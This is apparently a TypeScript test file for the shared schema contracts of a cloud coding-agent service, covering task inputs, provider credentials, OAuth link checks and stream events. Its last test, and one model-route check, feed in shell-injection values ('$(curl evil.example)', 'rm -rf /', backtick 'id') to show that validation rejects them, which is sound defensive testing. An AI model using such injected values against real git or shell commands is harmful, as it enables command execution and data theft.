import { describe, it, expect } from "bun:test";
import {
  RepoRefSchema,
  PublishReviewSchema,
  ResumeTaskSchema,
  CreateTaskInputSchema,
  TaskStatusSchema,
  TaskSchema,
  StreamEventSchema,
  getTaskChannel,
  AGENT_TOOLS,
  UserSchema,
  SaveCredentialsInputSchema,
  resolveTaskProvider,
  OpenCodeModelSchema,
  GrokBuildModelSchema,
  ProviderAuthFlowSchema,
  TerminalInputSchema,
  ClaudeCodeModelSchema,
  UserSettingsSchema,
  type TaskStatusEvent,
  AntigravityAuthChallengeSchema,
  AntigravityCodeSchema,
  AntigravityVerificationUrlSchema,
  AntigravityVerificationRetrySchema,
  getAvailableModels,
} from "./index";

describe("Domain contracts (@cloud-worker/shared)", () => {
  it("accepts Codex catalog efforts and rejects arbitrary values", () => {
    const input = { repo: { owner: "x", repo: "y" }, prompt: "hello", model: "gpt-new" };
    for (const reasoningEffort of ["minimal", "xhigh", "max", "ultra", "persistent"] as const) {
      expect(CreateTaskInputSchema.parse({ ...input, reasoningEffort }).reasoningEffort).toBe(reasoningEffort);
    }
    expect(CreateTaskInputSchema.safeParse({ ...input, reasoningEffort: "unknown" }).success).toBe(false);
  });

  it("keeps Grok Build on its signed-in account and validates its catalog route", () => {
    const input = { harness: "grok-build", repo: { owner: "x", repo: "y" }, prompt: "hello", model: "grok-build/composer-2.5" };
    expect(GrokBuildModelSchema.parse(CreateTaskInputSchema.parse(input).model)).toBe("composer-2.5");
    expect(resolveTaskProvider("grok-build/claude-sonnet")).toBe("grok-build");
    expect(resolveTaskProvider("grok-build")).toBe("grok-build");
    for (const override of [{ harness: "claude" }, { model: "codex" }, { model: "grok-build" },
      { model: "grok-build/../x" }, { reasoningEffort: "high" }]) {
      expect(CreateTaskInputSchema.safeParse({ ...input, ...override }).success).toBe(false);
    }
    expect(SaveCredentialsInputSchema.safeParse({ provider: "grok-build", authMode: "api_key", credential: "x" }).success).toBe(false);
  });

  it("binds review actions to a revision and commit, never a client-selected branch", () => {
    const ref = { revision: crypto.randomUUID(), head: "a".repeat(40) };
    const publish = { ...ref, title: "Update UI", body: "", draft: true, finishSession: false };
    expect(PublishReviewSchema.parse(publish)).toEqual(publish);
    expect(PublishReviewSchema.safeParse({ ...publish, branch: "other" }).success).toBe(false);
    expect(ResumeTaskSchema.safeParse({ ...ref, prompt: " " }).success).toBe(false);
    expect(ResumeTaskSchema.safeParse({ ...ref, prompt: "fix", head: "main" }).success).toBe(false);
    expect(StreamEventSchema.safeParse({
      type: "review", timestamp: 1, taskId: "chat",
      review: { ...ref, delivery: "pushed", turn: 1, title: "Update", body: "", complete: true, hasChanges: true },
    }).success).toBe(true);
  });

  it("keeps the private device grant out of subscription flow responses", () => {
    const flow = ProviderAuthFlowSchema.parse({
      id: "login", userId: "owner", provider: "opencode", phase: "waiting_for_user",
      createdAt: 1, expiresAt: 2, userCode: "EXAMPLE", device_code: "private",
    });
    expect(flow.userCode).toBe("EXAMPLE");
    expect(flow).not.toHaveProperty("device_code");
    expect(TerminalInputSchema.safeParse({ flowId: crypto.randomUUID(), ciphertext: "plaintext" }).success).toBe(false);
    expect(ClaudeCodeModelSchema.safeParse("claude-code/sonnet").success).toBe(true);
    expect(ClaudeCodeModelSchema.safeParse("claude-code/custom").success).toBe(false);
  });

  it("keeps OpenCode keys and model routes separate from direct providers", () => {
    const input = { provider: "opencode", authMode: "api_key", credential: " oc_sk_example_test " };
    expect(SaveCredentialsInputSchema.parse(input).credential).toBe("oc_sk_example_test");
    expect(SaveCredentialsInputSchema.safeParse({ ...input, authMode: "subscription" }).success).toBe(false);
    expect(SaveCredentialsInputSchema.safeParse({ ...input, credential: "sk-ant-api03-test" }).success).toBe(false);
    expect(resolveTaskProvider("opencode/claude-sonnet-5-5")).toBe("opencode");
    expect(resolveTaskProvider("opencode-go/glm-5.3")).toBe("opencode");
    expect(OpenCodeModelSchema.parse("opencode-go/glm-5.3")).toEqual({ go: true, model: "glm-5.3" });
    for (const model of ["opencode", "opencode/../x", "opencode/example;echo"]) {
      expect(CreateTaskInputSchema.safeParse({ repo: { owner: "x", repo: "y" }, prompt: "hello", model }).success).toBe(false);
    }
  });

  it("accepts a task-scoped Antigravity request and only a Google code challenge", () => {
    const task = CreateTaskInputSchema.parse({
      model: "antigravity", repo: { owner: "example", repo: "project", branch: "release", installationId: 123 }, prompt: "Add a regression test",
    });
    expect(task.model).toBe("antigravity");
    expect(task.repo).toEqual({ owner: "example", repo: "project", branch: "release", installationId: 123 });
    expect(getAvailableModels("antigravity").map((model) => model.id)).toEqual(["antigravity"]);
    expect(TaskStatusSchema.parse("awaiting_auth")).toBe("awaiting_auth");
    expect(TaskStatusSchema.parse("awaiting_verification")).toBe("awaiting_verification");
    const url = new URL("https://accounts.google.com/o/oauth2/auth");
    url.search = new URLSearchParams({ state: "test", response_type: "code", redirect_uri: "https://antigravity.google/oauth-callback" }).toString();
    const challenge = { authorizationUrl: url.href, expiresAt: Date.now() + 1000 };
    expect(AntigravityAuthChallengeSchema.safeParse(challenge).success).toBe(true);
    url.searchParams.set("redirect_uri", "http://localhost:3000/callback");
    expect(AntigravityAuthChallengeSchema.safeParse({ ...challenge, authorizationUrl: url.href }).success).toBe(false);
    expect(AntigravityAuthChallengeSchema.safeParse({ ...challenge, authorizationUrl: "not-a-url" }).success).toBe(false);
    expect(AntigravityCodeSchema.safeParse({ code: "test-code\nsecond" }).success).toBe(false);
  });
  it("accepts only Google account verification links", () => {
    expect(AntigravityVerificationUrlSchema.safeParse("https://accounts.google.com/v3/signin/continue?plt=test").success).toBe(true);
    expect(AntigravityVerificationUrlSchema.safeParse("https://accounts.google.com.signin.example/v3/signin/continue").success).toBe(false);
    expect(AntigravityVerificationUrlSchema.safeParse("https://accounts.google.com/url?q=https://example.com").success).toBe(false);
    expect(AntigravityVerificationRetrySchema.safeParse({ challengeId: crypto.randomUUID() }).success).toBe(true);
    expect(AntigravityVerificationRetrySchema.safeParse({}).success).toBe(false);
  });
  it("validates a complete task payload", () => {
    const validTask = {
      id: "550e8400-e29b-41d4-a716-446655440000",
      status: "running",
      repo: {
        owner: "test-user",
        repo: "test-repo",
        branch: "main",
        installationId: 12345,
      },
      prompt: "Fix the memory leak in worker.ts",
      model: "claude-3-7-sonnet-20250219",
      workingBranch: "agent/patch-550e8400",
      sandboxId: "e2b-sandbox-abc123",
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    };

    const parsed = TaskSchema.parse(validTask);
    expect(parsed.id).toBe(validTask.id);
    expect(parsed.status).toBe("running");
  });

  it("rejects invalid task status", () => {
    expect(() => {
      TaskStatusSchema.parse("invalid_status");
    }).toThrow();
  });

  it("correctly narrows discriminated union stream events", () => {
    const stdoutEvent = {
      type: "stdout",
      taskId: "task-1",
      data: "npm test output...",
      timestamp: Date.now(),
    };

    const parsed = StreamEventSchema.parse(stdoutEvent);
    expect(parsed.type).toBe("stdout");
    if (parsed.type === "stdout") {
      expect(parsed.data).toBe("npm test output...");
    }
  });

  it("carries a pull request URL without changing task status", () => {
    const completion = { type: "done", taskId: "chat", timestamp: 8, resumedAt: 5 } as const;
    expect(StreamEventSchema.parse(completion)).toEqual(completion);
    const status: TaskStatusEvent = {
      type: "status",
      taskId: "task-1",
      status: "running",
      timestamp: Date.now(),
    };
    const pullRequestUrl = "https://github.com/example/repo/pull/1";

    expect(StreamEventSchema.parse({ ...status, pullRequestUrl })).toEqual({ ...status, pullRequestUrl });
    expect(StreamEventSchema.parse(status)).toEqual(status);
    expect(StreamEventSchema.safeParse({ ...status, pullRequestUrl: "invalid" }).success).toBe(false);
  });

  it("validates tool result event with exit code", () => {
    const toolResultEvent = {
      type: "tool_result",
      taskId: "task-1",
      callId: "call_abc",
      tool: "bash",
      output: "Tests passed: 5/5",
      exitCode: 0,
      isError: false,
      timestamp: Date.now(),
    };

    const parsed = StreamEventSchema.parse(toolResultEvent);
    expect(parsed.type).toBe("tool_result");
  });

  it("formats task pub/sub channel names consistently", () => {
    expect(getTaskChannel("task-999")).toBe("task:task-999:events");
  });

  it("exports all 5 canonical agent tools for Anthropic SDK", () => {
    expect(AGENT_TOOLS.length).toBe(5);
    const toolNames = AGENT_TOOLS.map((t) => t.name);
    expect(toolNames).toEqual(["bash", "read_file", "write_file", "list_dir", "git_diff"]);
  });

  it("validates GitHub domain contracts", async () => {
    const { GitHubInstallationSchema, GitHubRepositorySchema, CreatePullRequestInputSchema, PullRequestResultSchema } = await import("./github");

    const installation = GitHubInstallationSchema.parse({
      id: 98765,
      accountLogin: "acme-corp",
      accountType: "Organization",
      repositorySelection: "selected",
      appSlug: "cloud-worker-bot",
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    expect(installation.id).toBe(98765);
    expect(installation.accountType).toBe("Organization");

    const repository = GitHubRepositorySchema.parse({
      id: 112233,
      owner: "acme-corp",
      name: "payment-api",
      fullName: "acme-corp/payment-api",
      private: true,
      defaultBranch: "main",
      htmlUrl: "https://github.com/acme-corp/payment-api",
      installationId: 98765,
    });
    expect(repository.name).toBe("payment-api");
    expect(repository.private).toBe(true);

    const prInput = CreatePullRequestInputSchema.parse({
      installationId: 98765,
      owner: "acme-corp",
      repo: "payment-api",
      branch: "agent/patch-abc",
      baseBranch: "main",
      title: "fix: resolve memory leak in worker",
      body: "## Summary\n\nFixed event listener leak in Redis subscriber.",
    });
    expect(prInput.branch).toBe("agent/patch-abc");

    const prResult = PullRequestResultSchema.parse({
      pullRequestNumber: 42,
      pullRequestUrl: "https://github.com/acme-corp/payment-api/pull/42",
      state: "open",
    });
    expect(prResult.pullRequestNumber).toBe(42);
  });

  it("validates user profile, credentials, and settings contracts", () => {
    const user = UserSchema.parse({
      id: "usr_123",
      githubId: 12345678,
      username: "octocat",
      email: "octocat@github.com",
      avatarUrl: "https://avatars.githubusercontent.com/u/12345678",
      defaultModel: "codex",
      defaultAuthMode: "subscription",
      onboardingCompleted: false,
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    expect(user.username).toBe("octocat");
    expect(user.onboardingCompleted).toBe(false);

    const creds = SaveCredentialsInputSchema.parse({
      provider: "codex",
      authMode: "subscription",
      credential: '{"tokens":{"access_token":"token"}}',
    });
    expect(creds.provider).toBe("codex");

    const settings = UserSettingsSchema.parse({
      user: {
        id: user.id,
        githubId: user.githubId,
        username: user.username,
        email: user.email,
        avatarUrl: user.avatarUrl,
        defaultModel: user.defaultModel,
        defaultAuthMode: user.defaultAuthMode,
        onboardingCompleted: user.onboardingCompleted,
      },
      configuredProviders: [
        {
          provider: "codex",
          authMode: "subscription",
          updatedAt: new Date().toISOString(),
        },
      ],
      linkedInstallationsCount: 1,
    });
    expect(settings.configuredProviders.length).toBe(1);
    expect(settings.linkedInstallationsCount).toBe(1);
  });

  it("validates multi-turn task fields and follow-up stream events", () => {
    // 1. Task with waiting_input, currentTurn, and warmExpiresAt
    const multiTurnTask = TaskSchema.parse({
      id: "task-multi-turn",
      status: "waiting_input",
      repo: {
        owner: "test-user",
        repo: "test-repo",
      },
      prompt: "Step 1: add endpoint",
      model: "claude-3-7-sonnet-20250219",
      workingBranch: "agent/patch-multi-turn",
      currentTurn: 2,
      queuedPrompt: "Step 2: add unit tests",
      warmExpiresAt: new Date(Date.now() + 600_000).toISOString(),
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    expect(multiTurnTask.status).toBe("waiting_input");
    expect(multiTurnTask.currentTurn).toBe(2);
    expect(multiTurnTask.queuedPrompt).toBe("Step 2: add unit tests");

    // 2. prompt_queued event
    const queuedEvent = StreamEventSchema.parse({
      type: "prompt_queued",
      taskId: "task-multi-turn",
      prompt: "Step 2: add unit tests",
      timestamp: Date.now(),
    });
    expect(queuedEvent.type).toBe("prompt_queued");

    // 3. turn_start event
    const turnStartEvent = StreamEventSchema.parse({
      type: "turn_start",
      taskId: "task-multi-turn",
      turn: 2,
      prompt: "Step 2: add unit tests",
      timestamp: Date.now(),
    });
    expect(turnStartEvent.type).toBe("turn_start");
  });

  it("validates structured agent output and token usage events", () => {
    // 1. agent_message event (final assistant text from a structured harness)
    const messageEvent = StreamEventSchema.parse({
      type: "agent_message",
      taskId: "task-1",
      message: "Fixed the failing test by correcting the add() implementation.",
      timestamp: Date.now(),
    });
    expect(messageEvent.type).toBe("agent_message");
    if (messageEvent.type === "agent_message") {
      expect(messageEvent.message).toContain("Fixed the failing test");
      expect(messageEvent.append).toBeUndefined();
      expect(StreamEventSchema.parse({ ...messageEvent, append: true })).toMatchObject({ append: true });
    }

    // 2. usage event with real token counts from the harness
    const usageEvent = StreamEventSchema.parse({
      type: "usage",
      taskId: "task-1",
      inputTokens: 12000,
      cachedInputTokens: 9500,
      outputTokens: 2300,
      totalTokens: 14300,
      model: "gpt-5.6-luna",
      timestamp: Date.now(),
    });
    expect(usageEvent.type).toBe("usage");
    if (usageEvent.type === "usage") {
      expect(usageEvent.totalTokens).toBe(14300);
      expect(usageEvent.cachedInputTokens).toBe(9500);
    }

    // 3. usage event without optional fields still validates
    const minimalUsage = StreamEventSchema.parse({
      type: "usage",
      taskId: "task-1",
      inputTokens: 10,
      outputTokens: 5,
      totalTokens: 15,
      timestamp: Date.now(),
    });
    expect(minimalUsage.type).toBe("usage");

    // 4. usage event rejects negative token counts
    expect(() => {
      StreamEventSchema.parse({
        type: "usage",
        taskId: "task-1",
        inputTokens: -1,
        outputTokens: 5,
        totalTokens: 4,
        timestamp: Date.now(),
      });
    }).toThrow();
  });

  it("rejects repo ref fields carrying shell metacharacters", () => {
    // Injection payloads must fail validation before reaching git commands
    const injection = 'main" "$(curl evil.example)"';
    expect(RepoRefSchema.safeParse({ owner: "acme", repo: "api", branch: injection }).success).toBe(false);
    expect(RepoRefSchema.safeParse({ owner: "acme; rm -rf /", repo: "api" }).success).toBe(false);
    expect(RepoRefSchema.safeParse({ owner: "acme", repo: "api", branch: "main", baseCommit: "abc`;id`" }).success).toBe(false);

    // Legitimate git identifiers still pass
    expect(RepoRefSchema.safeParse({ owner: "acme-corp", repo: "payment.service", branch: "feature/auth-v2" }).success).toBe(true);
    expect(
      RepoRefSchema.safeParse({ owner: "acme", repo: "api", branch: "main", baseCommit: "a1b2c3d4e5f6" }).success,
    ).toBe(true);

    // The task creation contract enforces the same rules end to end
    const maliciousCreate = CreateTaskInputSchema.safeParse({
      repo: { owner: "acme", repo: "api", branch: injection },
      prompt: "fix bug",
      model: "codex",
    });
    expect(maliciousCreate.success).toBe(false);
  });
});
